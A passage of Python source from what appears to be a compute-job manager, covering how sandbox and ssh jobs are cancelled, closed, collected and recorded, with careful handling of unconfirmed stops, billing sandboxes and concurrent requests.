            reason=reason,
            termination_reason=termination,
        )

    def _give_up_pending(self, job: dict, state: str = "") -> dict | None:
        """Record the end of a sandbox job that waited for its files.

        It was seen over, and nobody can ask it again. That is not a job without an exit
        code, or one that a stop has ended: what is lost now is its files. ``state`` is
        why nobody could ask, if the sandbox was not simply destroyed.
        """
        over = self._seen_over(job) or _AlreadyOver(None)
        unknown = state == "unknown"
        whereabouts = _FILES_ELSEWHERE if unknown else "they go with its sandbox"
        error, row = "", self._recorded(job)
        if self._out_of_reach(row):
            # Its note says how to get at them, and that is no use any more.
            if unknown:
                error = job["sandbox_id"]
            else:
                stopped = _SANDBOX_STOPPED in row["reason"]
                error = _STOPPED_AND_GONE if stopped else _NOBODY_TO_ASK
        return self._give_up_files(job, over, whereabouts, error)

    def _collect_ended(
        self, job: dict, over: _AlreadyOver, failed_before: bool
    ) -> str | None:
        """Collect a finished job for `_settle`.

        Returns None once its outcome is on record, and the error when its files
        are to be given up. Raises while they may still arrive.
        """
        job_id = job["job_id"]
        kind = states.REASON_CANCEL_UNCONFIRMED
        missing = ""
        try:
            result = self._collect(job)
        except Exception as exc:  # noqa: BLE001 - whatever it was, they are not here
            error = missing = str(exc) or type(exc).__name__
        else:
            if states.is_terminal(result.get("status")):
                if not result.get("cached"):
                    harvest = self._with_job_facts(job, result)
                    register = getattr(_REGISTERING, "register", None)
                    if register is not None:
                        register(harvest)
                    else:
                        self._stopped.harvests.append(harvest)
                return None
            error = str(result.get("reason") or "the job is reported as running")
            if result.get("host_answered") is False:
                kind = "remote_unreachable"
                missing = f"{_HOST_SILENT}ssh {job['alias']} echo ok"
            elif result.get("error_kind") == "harvest_pending":
                kind = "remote_unreachable"
            else:
                # Asked again, the remote did not say that the job is over.
                failed_before = False
                if job["provider"].startswith("byoc:"):
                    # What was read in its directory is so. The sandbox went meanwhile.
                    error = missing = _NOBODY_TO_ASK
        if missing:
            # The stop had read the exit code just before, so the job is over all the same.
            self._note_live(job, _HARVEST_PENDING + missing)
            # The stop that gives the files up may not be able to ask again.
            self._event(
                job_id, "harvest_pending", {**over._asdict(), "reason": missing}
            )
        if failed_before:
            return missing or error
        raise ComputeError(
            f"job {job_id!r} had already ended (exit {over.exit_code}), but its files "
            f"could not be collected: {error}. Nothing was cancelled. Poll it "
            f"again, or stop it again to give the files up",
            kind,
            indeterminate=True,
        )

    def take_stop_harvests(self) -> list[dict]:
        """What this thread's last cancel or close collected, handed out once.

        Nothing under `register_collected_jobs`, which was given it already.
        """
        harvests: list[dict] = self._stopped.__dict__.pop("harvests", [])
        return harvests

    def _terminate_sandbox(self, pid: str, sandbox_id: str) -> None:
        """Ask the provider to destroy one sandbox. Raises unless it agrees."""
        self._ask_sandbox(pid, "terminate", {"sandbox_id": sandbox_id})
        # Only on that confirmation: a sandbox that may still be there may still
        # bill, and the next job had better use it than pay for a second one.
        #
        # Forgotten here first: who asked for this needs no note about it.
        self._forget_sandbox(pid, sandbox_id)
        _DESTROYED_SANDBOXES.add((self._install_id, pid, sandbox_id))

    def _release_sandbox(
        self,
        pid: str,
        sandbox_id: str,
        collected: list[dict],
        only_for: Collection[str] | None = None,
        gives_up: bool = False,
    ) -> None:
        """Destroy one sandbox, once what had finished in it has been collected.

        Whoever is being stopped, the files of every job in there go with it.
        Raises unless the provider confirmed. ``collected`` receives the jobs
        that were found over, also when the sandbox then could not be destroyed.
        Those still live are over as well now; :meth:`_end_jobs_in` says so.

        With ``only_for`` it raises :class:`_InUse` instead if a job that is not
        among these is in there. That is asked when no other can enter any more.

        If nobody can ask about the jobs in there, it raises and ends nothing, unless it
        ``gives_up`` and their records said so before. It then destroys a sandbox that
        was stopped. For one that the provider does not know it raises
        :class:`_OutOfReach`: no job in there is live on record any more.
        """
        there: list[dict] = []
        destroyed_it = False
        # As it was before this stop began. What another one writes there meanwhile is a
        # warning that nobody has seen.
        told = {
            job["job_id"]: str(self._recorded(job).get("reason") or "")
            for job in self._live_jobs_in(pid, sandbox_id)
        }
        # Once at most, for whatever comes out of it ends this. A provider that contradicts
        # itself about the sandbox must not keep a stop here for good.
        while not self._is_destroyed(pid, sandbox_id):
            try:
                with self._at_work_on(pid, sandbox_id):
                    there = self._live_jobs_in(pid, sandbox_id)
                    if only_for is not None and self._another_job_in(
                        pid, sandbox_id, only_for
                    ):
                        raise _InUse(
                            f"sandbox {sandbox_id!r} goes on running, because another "
                            f"job of this session is in it or on its way there"
                        )
                    self._collect_all_ended(pid, sandbox_id, collected, told)
                    if not gives_up:
                        self._refuse_what_only_a_cancel_does(sandbox_id, there)
                    self._terminate_sandbox(pid, sandbox_id)
                    destroyed_it = True
            except _OutOfReach as error:
                if self._another_stop_destroys(pid, sandbox_id):
                    break
                self._refuse_news(
                    sandbox_id, error.state, there, told if gives_up else {}
                )
                if error.state == "stopped":
                    try:
                        with self._at_work_on(pid, sandbox_id):
                            # First of all: if the provider does not confirm that, what
                            # they left is still there, and their records go on saying so.
                            self._terminate_sandbox(pid, sandbox_id)
                            destroyed_it = True
                            # And before another stop takes them for jobs at work.
                            collected += self._end_out_of_reach(
                                sandbox_id, error.state, there
                            )
                            break
                    except _OutOfReach as gone:
                        # Somebody removed it meanwhile, with all that was to go anyhow.
                        # Asked again, a provider may go on calling it stopped for ever.
                        if self._another_stop_destroys(pid, sandbox_id):
                            break
                        error = gone
                ended = self._end_out_of_reach(sandbox_id, error.state, there)
                collected += ended
                only = ". Its jobs are over on record only" if ended else ""
                raise _OutOfReach(error.state, f"{error}{only}") from error
        if not destroyed_it:
            # The stop that did may not have written down yet what it has ended.
            self._another_stop_destroys(pid, sandbox_id)
        self._forget_sandbox(pid, sandbox_id)
        for job in self._live_jobs_in(pid, sandbox_id):
            if self._files_pending(self._recorded(job)):
                self._give_up_pending(job)
                collected.append(job)

    @contextmanager
    def _at_work_on(self, pid: str, sandbox_id: str) -> Iterator[None]:
        """Have a stop among those at work on a sandbox, see :data:`_AT_WORK`."""
        me = object()
        with _AT_WORK_LOCK:
            _AT_WORK[me] = (self._install_id, pid, sandbox_id)
        try:
            yield
        finally:
            with _AT_WORK_LOCK:
                del _AT_WORK[me]

    def _another_stop_destroys(self, pid: str, sandbox_id: str) -> bool:
        """Whether a sandbox is out of reach because another stop has destroyed it.

        That one says so once the provider has confirmed, so this waits for it. Not for
        long, for it may be collecting files, or destroy a large sandbox. If it is still
        at work then, what this one has found is no more than what the other one does, so
        it raises. And the caller has left by now, or two that find the same would wait
        for each other.
        """
        patience = time.monotonic() + self._CANCEL_TIMEOUT_S
        while self._stops_at(pid, sandbox_id):
            if time.monotonic() > patience:
                raise _Busy(
                    _ANOTHER_REQUEST,
                    states.REASON_CANCEL_UNCONFIRMED,
                    indeterminate=True,
                )
            time.sleep(0.2)
        return self._is_destroyed(pid, sandbox_id)

    def _refuse_what_only_a_cancel_does(
        self, sandbox_id: str, there: list[dict]
    ) -> None:
        """Raise if a sandbox may still be stopped, with what the jobs ``there`` left in
        it. Their records say so until it answers, and it has just been asked."""
        note = _SANDBOX_STOPPED + sandbox_id
        for job in there:
            on_record = str(self._recorded(job).get("reason") or "")
            if self._still_live(job) and on_record.endswith(note):
                raise _HeldBack(
                    f"{note}. It gave no answer now. Nothing was cancelled",
                    states.REASON_CANCEL_UNCONFIRMED,
                    indeterminate=True,
                )

    def _refuse_news(
        self, sandbox_id: str, state: str, there: list[dict], told: dict[str, str]
    ) -> None:
        """Raise if it is news for a job ``there`` that nobody can be asked about it.

        ``told`` is what the records said before. This changes nothing but them. Until
        somebody has read that, they can still have what these jobs left. After that the
        jobs would hold their slots for good, if the sandbox does not come back.
        """
        note = _OUT_OF_REACH[state] + sandbox_id
        known = (note, _HARVEST_PENDING + note)
        news = [
            job
            for job in there
            if self._still_live(job) and told.get(job["job_id"]) not in known
        ]
        for job in news:
            self._note_live(job, note)
        if news:
            raise _HeldBack(
                f"{note}. Nothing was cancelled. A cancel that comes now gives up every "
                f"job in there; a close never does",
                states.REASON_CANCEL_UNCONFIRMED,
                indeterminate=True,
            )

    def _end_out_of_reach(
        self, sandbox_id: str, state: str, there: list[dict]
    ) -> list[dict]:
        """End the jobs that were ``there`` when nobody could be asked about a sandbox."""
        note = _OUT_OF_REACH[state] + sandbox_id
        live = [(job, self._recorded(job)) for job in there if self._still_live(job)]
        for job, row in live:
            if self._files_pending(row):
                conflict = self._give_up_pending(job, state)
            else:
                why = note
                if state == "stopped":
                    why = self._why_unstarted(job) or _GIVEN_UP
                ended = self._end_without_code(job, why, gone=state)
                conflict = ended.get("conflict")
            # For `_already_terminal`: it did not end before this stop.
            job["given_up"] = conflict is None
        return [job for job, _row in live]

    def _collect_all_ended(
        self, pid: str, sandbox_id: str, collected: list[dict], told: dict[str, str]
    ) -> None:
        """Collect every job that is over in a sandbox which a stop is to destroy.

        To bring back the files of one may take minutes, and another may end meanwhile.
        So each has to answer once more after the last of these, whether the files came
        or not. If those of one do not, the others are collected all the same before this
        raises. Then a second stop has nothing left to wait for.

        If they do not come for the second time, they are given up, but only once the
        sandbox is destroyed (:meth:`_release_sandbox`). Until then they are there.

        A question without an answer is asked once more, after all the others. It does
        not keep a sandbox running and billing, and a provider that hangs may do so for
        every job. So one of these gets ``_CANCEL_TIMEOUT_S``, and all together twice
        that. A job that ends without an answer has that on record.
        """
        kept_back: dict[str, ComputeError] = {}
        given_up: set[str] = set()
        nobody_to_ask: _OutOfReach | None = None
        failures: dict[str, int] = {}
        # Which came first, by number: the last question about a job, or the last time
        # that the files of one were asked for.
        turn = itertools.count(1)
        asked: dict[str, int] = {}
        collected_last = 0
        patience = 2.0 * self._CANCEL_TIMEOUT_S

        def has_to_answer(job_id: str) -> bool:
            if job_id in kept_back or job_id in given_up:
                return False
            if failures.get(job_id, 0) > 1:
                return False
            return job_id in failures or asked.get(job_id, 0) <= collected_last

        while waiting := [
            job
            for job in self._live_jobs_in(pid, sandbox_id)
            if has_to_answer(job["job_id"])
        ]:
            if patience <= 0:
                for job in waiting:
                    job["unanswered"] = True
                break
            # Those that gave no answer come after all the others.
            job = min(
                waiting,
                key=lambda job: (
                    failures.get(job["job_id"], 0),
                    asked.get(job["job_id"], 0),
                ),
            )
            job_id = job["job_id"]
            asked[job_id] = next(turn)
            started = time.monotonic()
            try:
                over = self._look_in_sandbox(
                    pid, job, min(patience, self._CANCEL_TIMEOUT_S)
                )
            except _OutOfReach as error:
                nobody_to_ask = error
                break
            except Exception:  # noqa: BLE001 - whatever it was, no answer
                patience -= time.monotonic() - started
                failures[job_id] = failures.get(job_id, 0) + 1
                job["unanswered"] = True
                continue
            job["unanswered"] = False
            failures.pop(job_id, None)
            if over is None:
                continue
            try:
                failed_before = told.get(job_id, "").startswith(_HARVEST_PENDING)
                self._settle(job, over, failed_before, gives_up=False)
            except ComputeError as error:
                kept_back[job_id] = error
            else:
                if self._still_live(job):
                    given_up.add(job_id)
                else:
                    collected.append(job)
            collected_last = next(turn)
        # Another request may have brought the files of some of these meanwhile. Nothing
        # has to wait for them any more.
        live = {job["job_id"] for job in self._live_jobs_in(pid, sandbox_id)}
        left = {job_id: error for job_id, error in kept_back.items() if job_id in live}
        if left:
            errors = list(left.values())
            text, kind = "\n".join(map(str, errors)), errors[0].error_kind
            waiting = tuple(
                job_id for job_id, error in left.items() if not isinstance(error, _Busy)
            )
            if not waiting:
                raise _Busy(text, kind, indeterminate=True) from errors[0]
            held = _HeldBack(text, kind, indeterminate=True)
            held.waiting = waiting
            raise held from errors[0]
        if nobody_to_ask is not None:
            raise nobody_to_ask

    def _told(self, job: dict, kind: str) -> dict:
        """What the event of this kind says about a job, {} without one."""
        try:
            for event in self._store.compute_job_events(job["job_id"]):
                if event["kind"] == kind:
                    return dict(event["payload"] or {})
        except Exception:  # noqa: BLE001 - the stop itself went well
            pass
        return {}

    def _submit_error(self, job: dict) -> str:
        """Why the outcome of a job's submit was never known, "" if it was.

        Read from the event, because every other note on a live job may have taken the
        place of this one.
        """
        if self._told(job, "submit_confirmed"):
            return ""
        told = self._told(job, "submit_indeterminate")
        return str(told.get("error") or told.get("reason") or "")

    def _why_unstarted(self, job: dict) -> str:
        """As `_submit_error`, for a job whose sandbox has been destroyed since."""
        why = self._submit_error(job)
        if why.startswith(_NO_TIME_AND_STILL_THERE):
            return _NO_TIME_IN_A_NEW_ONE + str(job["sandbox_id"])
        return why

    def _lasting_reason(self, job: dict) -> str:
        """What is still worth saying about a live job once it has been stopped.

        Not the notes on it, which say why it may still be running.
        """
        return self._why_unstarted(job) or (
            _NOT_ANSWERED if job.get("unanswered") else ""
        )

    def _end_jobs_in(
        self,
        pid: str,
        sandbox_id: str,
        reason: str = states.REASON_SANDBOX_DESTROYED,
        *,
        only: str | None = None,
        event: str = "cancelled",
        **because: Any,
    ) -> tuple[list[str], list[dict]]:
        """Record as over what was still live in a sandbox that was destroyed.

        The jobs of a provider share one sandbox, so a stop that named one of
        them ended them all. Left live, the others would keep a slot each, and
        every later poll would address a sandbox that is not there.

        Returns the jobs it ended, and those that had ended in the meantime.
        """
        released: list[str] = []
        already: list[dict] = []
        for job in self._live_jobs_in(pid, sandbox_id):
            if only not in (None, job["job_id"]):
                continue
            conflict = self._commit_terminal(
                job,
                states.CANCELLED,
                event=event,
                event_payload={
                    "provider": f"byoc:{pid}",
                    "sandbox_id": sandbox_id,
                    **because,
                },
                terminal_at=_now_ms(),
                reason=self._lasting_reason(job),
                termination_reason=reason,
            )
            if conflict is None:
                released.append(job["job_id"])
            else:
                already.append(job)
        return released, already

    def _cancel_failure(self, error: ComputeError) -> ComputeError:
        """Map a terminate failure onto the closed-set cancel reasons.

        Confirmed cancel is a separate path. Anything short of a provider
        agreeing that the job is gone stays indeterminate so a caller cannot
        render it as cancelled.
        """
        kind = error.error_kind
        if kind in CANCEL_INDETERMINATE_REASONS:
            if error.indeterminate:
                return error
            return ComputeError(str(error), kind, indeterminate=True)
        message = str(error).lower()
        if (
            kind == "invalid_request"
            or "unsupported" in message
            or "not support" in message
        ):
            return ComputeError(
                str(error), "provider_cancel_unsupported", indeterminate=True
            )
        if (
            "could not reach" in message
            or "timed out" in message
            or "timeout" in message
            or "deadline" in message
        ):
            return ComputeError(str(error), "remote_unreachable", indeterminate=True)
        return ComputeError(
            str(error), states.REASON_CANCEL_UNCONFIRMED, indeterminate=True
        )

    @staticmethod
    def _why_not_stopped(job: dict, error: BaseException) -> str:
        """What the record of a job says after a stop that knows why it ended nothing."""
        if isinstance(error, _OtherMachine):
            return str(error)
        if isinstance(error, _Busy):
            return _ANOTHER_REQUEST
        if isinstance(error, _HeldBack):
            others = [other for other in error.waiting if other != job["job_id"]]
            return _HELD_BACK + ", ".join(others) if others else ""
        return ""

    def _record_unconfirmed_cancel(self, job: dict, error: ComputeError) -> None:
        """Leave the job live and record that a cancel was asked, not granted.

        Only a job that is still live carries the note. One that the poll
        thread, or this very cancel, has meanwhile found to be over gets
        neither the note nor the event. Its sandbox may still be there all the
        same, and then ``error`` names it.
        """
        family, pid = self._split(job["provider"])
        sandbox_id = str(job.get("sandbox_id") or "")
        if family == "byoc" and not self._is_destroyed(pid, sandbox_id):
            error.sandbox_id = sandbox_id
        if states.is_terminal(self._recorded(job).get("status")):
            return
        note = f"{_CANCEL_UNCONFIRMED}; the job may still be running and billing"
        self._note_live(job, self._why_not_stopped(job, error) or note)
        kept = self._recorded(job)
        if family == "byoc" and (self._out_of_reach(kept) or self._files_pending(kept)):
            # That outlasts what this cancel has to say.
            if isinstance(error, _Busy):
                error.hint = _ANOTHER_REQUEST
            elif not isinstance(error, _HeldBack):
                error.hint = _NOT_DESTROYED
        self._event(
            job["job_id"],
            "cancel_unconfirmed",
            {
                "error_kind": error.error_kind,
                "indeterminate": True,
            },
        )

    def cancel(self, kw: dict) -> dict:
        self._stopped.harvests = []
        with self._lock:
            job = self._jobs.get(kw["job_id"])
        if job is None:
            raise ComputeError(f"no such job {kw['job_id']!r}", "not_found")
        fam, rest = self._split(job["provider"])
        # For a sandbox job the record is asked too. Another request may have
        # ended it, and what a cancel destroys is the sandbox, where a newer job
        # may be running by now.
        if states.is_terminal(job.get("status")) or (
            fam == "byoc" and not self._still_live(job)
        ):
            # Already over. Signalling a finished job is not a cancel, and it
            # would be a remote call made for a fact we already hold.
            self._finish_resource(job["job_id"])
            return self._not_cancelled(job["status"])
        sandbox_id = str(job.get("sandbox_id") or "")
        collected: list[dict] = []
        out_of_reach = ""
        try:
            if fam == "ssh":
                self._stop_on_host(job)
            else:
                if not sandbox_id:
                    raise ComputeError(
                        f"job {job['job_id']!r} has no recorded sandbox to "
                        f"terminate; it may still be running and billing",
                        states.REASON_CANCEL_UNCONFIRMED,
                        indeterminate=True,
                    )
                self._release_sandbox(rest, sandbox_id, collected, gives_up=True)
        except _OutOfReach as error:
            out_of_reach = str(error)
        except ComputeError as error:
            # Every terminate failure is an unconfirmed stop, a provider's
            # `not_found` for a sandbox this side still holds included: that
            # is not "no such job" (the job exists and may be billing), and
            # `_cancel_failure` returns an already-closed-set error untouched.
            mapped = self._cancel_failure(error)
            self._record_unconfirmed_cancel(job, mapped)
            if mapped is error:
                raise
            raise mapped from error
        except Exception as error:  # noqa: BLE001
            # A helper that died before reading stdin (BrokenPipeError), a
            # reply file that is not JSON, an OSError from Popen: none is a
            # ComputeError, and every one of them leaves the remote in a state
            # this side cannot confirm. Unmapped, they escaped with no
            # `cancel_unconfirmed` record and no `indeterminate` flag, so the
            # SDK read them as a definite rejection.
            mapped = ComputeError(
                f"cancel failed on {job.get('alias') or job['provider']}: "
                f"{type(error).__name__}: {error}; the remote job may still be "
                f"running",
                states.REASON_CANCEL_UNCONFIRMED,
                indeterminate=True,
            )
            self._record_unconfirmed_cancel(job, mapped)
            raise mapped from error
        answer: dict[str, Any] = {"status": "cancelled"}
        if states.is_terminal(job.get("status")):
            answer = self._not_cancelled(job["status"])
            if out_of_reach:
                answer["hint"] = out_of_reach
                answer[states.REASON_SANDBOX_UNCONFIRMED] = sandbox_id
            elif job.get("given_up"):
                answer["hint"] = (
                    "its sandbox had been stopped, so nothing of the job was running; "
                    "this cancel has destroyed it, with whatever the jobs in it had left"
                )
        else:
            conflict = self._commit_terminal(
                job,
                states.CANCELLED,
                event="cancelled",
                terminal_at=_now_ms(),
                # An earlier unconfirmed attempt may have left "may still be
                # running and billing" on the row; a confirmed stop clears it,
                # or the Task Centre keeps warning about a job that is over.
                reason=_NOT_ANSWERED if job.get("unanswered") else "",
                termination_reason=states.REASON_USER_CANCELLED,
            )
            if conflict is not None:
                # The job had already ended by the time we stopped it. The
                # remote really was signalled, so the cancel was not a no-op —
                # but the outcome on record is the one that happened, and the
                # caller is told that rather than the one it asked for.
                answer = self._not_cancelled(conflict.get("status"))
        if fam == "byoc":
            # What else was in the sandbox, in the words `close` has for it. Nobody has
            # destroyed one that is out of reach: a job that got in since then runs on.
            released, ended = ([], [])
            if not out_of_reach:
                released, ended = self._end_jobs_in(
                    rest, sandbox_id, stopped_for=job["job_id"]
                )
            already = [
                self._already_terminal(other, "cancel")
                for other in (*collected, *ended)
                if other is not job
            ]
            if released:
                answer["released"] = released
            if already:
                answer["already_terminal"] = already
        return answer

    @staticmethod
    def _not_cancelled(actual: str | None) -> dict:
        """The answer to a cancel of a job that ended in some other way."""
        return {
            "status": actual,
            "conflict": {"requested": states.CANCELLED, "actual": actual},
            "hint": (
                "the job reached a terminal state before the cancel landed; that "
                "outcome is the one on record, and .result() returns it"
            ),
        }

    @staticmethod
    def _already_terminal(job: dict, stop: str) -> dict:
        """What a stop reports of a job that ended before it, on its own. Or that this
        cancel has given up, because nobody could ask about it. A close never does."""
        note = f"already terminal before this {stop}"
        if stop == "cancel" and job.get("given_up"):
            note = "given up by this cancel, because nobody could ask about it"
        return {"job_id": job["job_id"], "status": job["status"], "note": note}

    def close(self, kw: dict) -> dict:
        """Release the handle, terminating what it was holding.

        ``cancelled`` is a *terminal* state, and reconcile skips terminal rows.
        Writing it over every live job on the strength of having asked to close
        the handle was therefore a false negative with teeth: an ssh job was
        never signalled at all, a byoc terminate could fail or — after a
        restart, with ``_sandboxes`` empty — never be attempted, and the job
        kept running and kept billing while the ledger said it had been
        cancelled and nothing would ever look at it again.

        So each job is terminated individually and marked ``cancelled`` only on
        confirmation. Anything unconfirmed stays live, keeps its concurrency
        slot, and is reported back by name — the caller is told what it still
        owns rather than being quietly told it owns nothing.

        A job that turns out to have ended before the close is collected and
        recorded with its own outcome, as :meth:`cancel` does it, and is listed
        under ``already_terminal`` instead of ``released``.
        """
        self._stopped.harvests = []
        provider = kw["provider"]
        fam, rest = self._split(provider)
        released: list[str] = []
        unreleased: list[dict] = []
        already: dict[str, dict] = {}

        def _already_over(job: dict) -> None:
            already[job["job_id"]] = self._already_terminal(job, "close")

        named = [str(jid) for jid in kw.get("job_ids") or []]
        with self._lock:
            targets = [
                job
                for jid in named
                for job in [self._jobs.get(jid)]
                # Every live state, `staging` and `unknown` included: work whose
                # fate we do not know is exactly what must not be forgotten.
                if job is not None and states.is_live(job.get("status"))
            ]

        # byoc jobs share one sandbox per provider, so terminate it once and
        # let every job riding on it inherit that single verdict.
        sandbox_verdicts: dict[str, BaseException | None] = {}
        unconfirmed = False

        def _release(sandbox_id: str) -> BaseException | None:
            if sandbox_id not in sandbox_verdicts:
                collected: list[dict] = []
                _ours, attached = self._sandbox_ids_for(rest, named)
                only_for = named if sandbox_id in attached else None
                try:
                    self._release_sandbox(rest, sandbox_id, collected, only_for)
                    sandbox_verdicts[sandbox_id] = None
                except BaseException as exc:  # noqa: BLE001
                    sandbox_verdicts[sandbox_id] = exc
                for job in collected:
                    _already_over(job)
            return sandbox_verdicts[sandbox_id]

        for job in targets:
            jid = job["job_id"]
            job_fam = self._split(job["provider"])[0]
            if job_fam == "byoc" and not self._still_live(job):
                # As in `cancel`: somebody else has recorded its end, and a newer
                # job may be in its sandbox by now.
                _already_over(job)
                continue
            try:
                if job_fam == "ssh":
                    self._stop_on_host(job)
                else:
                    sandbox_id = str(job.get("sandbox_id") or "")
                    if not sandbox_id:
                        raise ComputeError(
                            "no recorded sandbox to terminate",
                            "unknown_state",
                            indeterminate=True,
                        )
                    failure = _release(sandbox_id)
                    if failure is not None and self._still_live(job):
                        raise failure
            except BaseException as exc:  # noqa: BLE001
                unreleased.append(
                    {
                        "job_id": jid,
                        "provider": job["provider"],
                        "status": job.get("status"),
                        "receipt": job.get("receipt"),
                        "error": str(exc),
                    }
                )
                if not isinstance(exc, _InUse):  # nobody asked that one to stop
                    unconfirmed = True
                    note = self._why_not_stopped(job, exc)
                    self._note_live(job, note or f"{_CLOSE_UNCONFIRMED}: {exc}")
                    self._event(jid, "close_unconfirmed", {"error": str(exc)})
                continue
            if not self._still_live(job):
                _already_over(job)
                continue
            # In-memory only meant a restart rehydrated the job as live, so it
            # kept occupying a concurrency slot and kept being reconciled
            # against a provider that had already released it. Ledger first,
            # for the same reason as `cancel`: a close that lost the race to a
            # result used to report a release of a job it never ended.
            conflict = self._commit_terminal(
                job,
                states.CANCELLED,
                event="closed",
                event_payload={"provider": provider},
                terminal_at=_now_ms(),
                reason=self._lasting_reason(job),
                termination_reason=states.REASON_HANDLE_CLOSED,
            )
            if conflict is not None:
                _already_over(job)
                continue
            released.append(jid)

        # The warm sandbox outlives the jobs that ran in it, so release it even
        # when no job ids were named. After a restart `_sandboxes` is empty and
        # the only surviving name for a container is the one on its job rows —
        # which is why those are consulted too.
        terminated = True
        if fam == "byoc":
            ours, attached = self._sandbox_ids_for(rest, named)
            # Those of the loop above as well: whatever else was in there is over too.
            for sandbox_id in dict.fromkeys([*sandbox_verdicts, *ours, *attached]):
                if _release(sandbox_id) is not None:
                    # Drop the id only once the provider has confirmed the
                    # sandbox is gone. Forgetting it on a failed terminate is
                    # how a sandbox bills forever with nothing left in this
                    # process able to name it.
                    terminated = False
                    continue
                # byoc jobs share one sandbox per provider, and this loop
                # releases every sandbox the manager can name — including ones
                # carrying live jobs this handle never listed (a restart, or a
                # second handle, leaves exactly such rows). Transitioning only
                # the named targets left those jobs live in memory and in the
                # ledger: they kept a concurrency slot and later polls addressed
                # a sandbox that no longer exists. The sandbox is confirmed gone,
                # so every live job riding it is over too.
                others, ended = self._end_jobs_in(
                    rest, sandbox_id, states.REASON_HANDLE_CLOSED, event="closed"
                )
                released += others
                for job in ended:
                    _already_over(job)

        result = {
            "status": "closed",
            "sandbox_released": terminated and not unreleased,
            "released": released,
        }
        left = {
            at: error for at, error in sandbox_verdicts.items() if error is not None
        }
        if left:
            result["hint"] = "; ".join(
                self._whose(rest, sandbox_id, str(error))
                for sandbox_id, error in left.items()
            )
        if already:
            # Not a failure and not a release: the job ended on its own before
            # the close reached it, and the recorded outcome is its own.
            result["already_terminal"] = list(already.values())
        if unreleased:
            result["unreleased"] = unreleased
        if unconfirmed:
            result["error_kind"] = "unknown_state"
            # Nothing runs in a stopped sandbox, for one. And what such an error says is
            # what there is to do.
            if not any(isinstance(e, (_HeldBack, _Busy)) for e in left.values()):
                result["hint"] = (
                    "these jobs could not be confirmed stopped and are still "
                    "tracked as live; they may still be running and billing"
                )
        return result

    def _whose(self, pid: str, sandbox_id: str, note: str) -> str:
        """A note that speaks of one job, for an answer that is not about that one."""
        if not note.startswith(tuple(_OUT_OF_REACH.values())):
            return note
        jobs = ", ".join(job["job_id"] for job in self._live_jobs_in(pid, sandbox_id))
        return f"{jobs}: {note}" if jobs else note

    def _live_jobs_in(self, pid: str, sandbox_id: str) -> list[dict]:
        """Every live job in the given sandbox, by the record and by memory.

        Used when a stop destroys a sandbox: the jobs in it are over whether or
        not the caller named them. The record is read each time, because this
        manager may have been built, for one request on the page, before another
        one's submit had put its job on record there.
        """
        there = (f"byoc:{pid}", sandbox_id)
        rows: list[dict] = []
        if self._store is not None:
            try:
                rows = self._store.live_compute_jobs(
                    owner_key=self._owner_key, scoped=True
                )
            except Exception:  # noqa: BLE001 - go by what this manager knows
                pass
        with self._lock:
            for row in rows:
                if (row["provider"], row["sandbox_id"]) == there:
                    job = self._jobs.setdefault(row["job_id"], self._from_record(row))
                    job["sandbox_id"] = sandbox_id
            jobs = list(self._jobs.values())
        return [
            job
            for job in jobs
            if (job["provider"], job.get("sandbox_id")) == there
            and self._still_live(job)
        ]

    def _sandbox_ids_for(
        self, provider_id: str, named: Collection[str]
    ) -> tuple[list[str], list[str]]:
        """Every sandbox of one byoc provider that a close is to release, and those
        that it is to release only if nobody else is in there.

        The warm-reuse map is in-memory, so a restart left it empty and
        ``close`` had nothing to terminate. The job rows survive the restart,
        so they are the durable second source.

        For the session's own agent, that is. In a sub-agent, a job that came
        from the record is its parent's or a sibling's, and may be at work. The
        sub-agent releases the sandbox of one that it ``named``, because whoever
        rented it may be gone, but not while another job is in there. The session's
        own agent treats what a sub-agent has rented in the same way until that one
        has ended.
        """
        found: list[str] = []
        attached: list[str] = []
        warm = self._sandboxes.get(provider_id)
        if warm:
            found.append(warm)
        with self._lock:
            jobs = list(self._jobs.values())
        delegated = self._delegated()
        rented = set() if delegated else self._rented_by_sub_agents(provider_id)
        for job in jobs:
            if job.get("provider") != f"byoc:{provider_id}":
                continue
            sandbox_id = str(job.get("sandbox_id") or "")
            if not sandbox_id:
                continue
            listed = found
            if job.get("recovered") and (delegated or sandbox_id in rented):
                if job["job_id"] not in named:
                    continue
                listed = attached
            if sandbox_id not in listed:
                listed.append(sandbox_id)
        return found, [each for each in attached if each not in found]

    def _rented_by_sub_agents(self, provider_id: str) -> set[str]:
        """What this session's sub-agents that have not ended will release themselves."""
        with _SUB_AGENTS_LOCK:
            others = list(_SUB_AGENTS)
        return {
            sandbox_id
            for other in others
            if self._same_owner(other._owner_key)
            for sandbox_id in other._sandbox_ids_for(provider_id, ())[0]
        }

    def retire(self) -> None:
        """The sub-agent has ended. What it has not released is its session's to
        close from now on."""
        with _SUB_AGENTS_LOCK:
            _SUB_AGENTS.discard(self)

    def _another_job_in(
        self, pid: str, sandbox_id: str, named: Collection[str]
    ) -> bool:
        """Whether a live job that is not ``named`` is in there or on its way there."""
        if self._store is None:
            return False
        try:
            rows = self._store.live_compute_jobs(owner_key=self._owner_key, scoped=True)
        except Exception:  # noqa: BLE001 - nobody can tell, so leave it alone
            return True
        return any(
            row["provider"] == f"byoc:{pid}"
            and row["job_id"] not in named
            and _may_be_in(row, sandbox_id)
            for row in rows
        )

    def ssh(self, kw: dict) -> dict:
        """One synchronous command (call_command). byoc runs it inside the
        warm sandbox; ssh runs it over the alias."""
        provider = kw["provider"]
        fam, rest = self._split(provider)
        cmd = kw["command"]
        timeout_s = int(kw.get("timeout_seconds") or 60)
        if fam == "ssh":
            # `-t` goes between the program and the destination, so this one
            # cannot use `_ssh_argv` verbatim -- but it must not skip the check
            # either, which is how `scp` came to bypass even the shape guard.
            destination = self._named_destination(rest)
            shell = ["ssh"]
            if kw.get("login_shell"):
                shell += ["-t"]
            shell += [destination, cmd]
            # Audited before it runs, not after: a command that hangs or kills
            # the daemon must still leave a record that it was attempted.
            self._audit("compute_ssh_command", alias=destination, command=cmd[:2000])
            # The 64 KiB slices below bound what the *caller* sees; they did
            # nothing about what the daemon allocated to produce them, which on
            # a chatty or hostile alias is everything the link can deliver
            # inside `timeout_s`. The cap is applied while reading now.
            proc = _run_capped(shell, timeout=timeout_s)
            stdout, stderr = proc.stdout, proc.stderr
            out = {
                "stdout": stdout.decode("utf-8", "replace")[:_CALL_COMMAND_CAP],
                "stderr": stderr.decode("utf-8", "replace")[:_CALL_COMMAND_CAP],
                "exit_code": proc.returncode,
            }
            # Said, not silently swallowed: a command whose output was cut is
            # not a command that produced that much and no more. *Both* cuts
            # count — the read ceiling above and this slice — because reporting
            # only the first would let `stdout_truncated: False` mean "you have
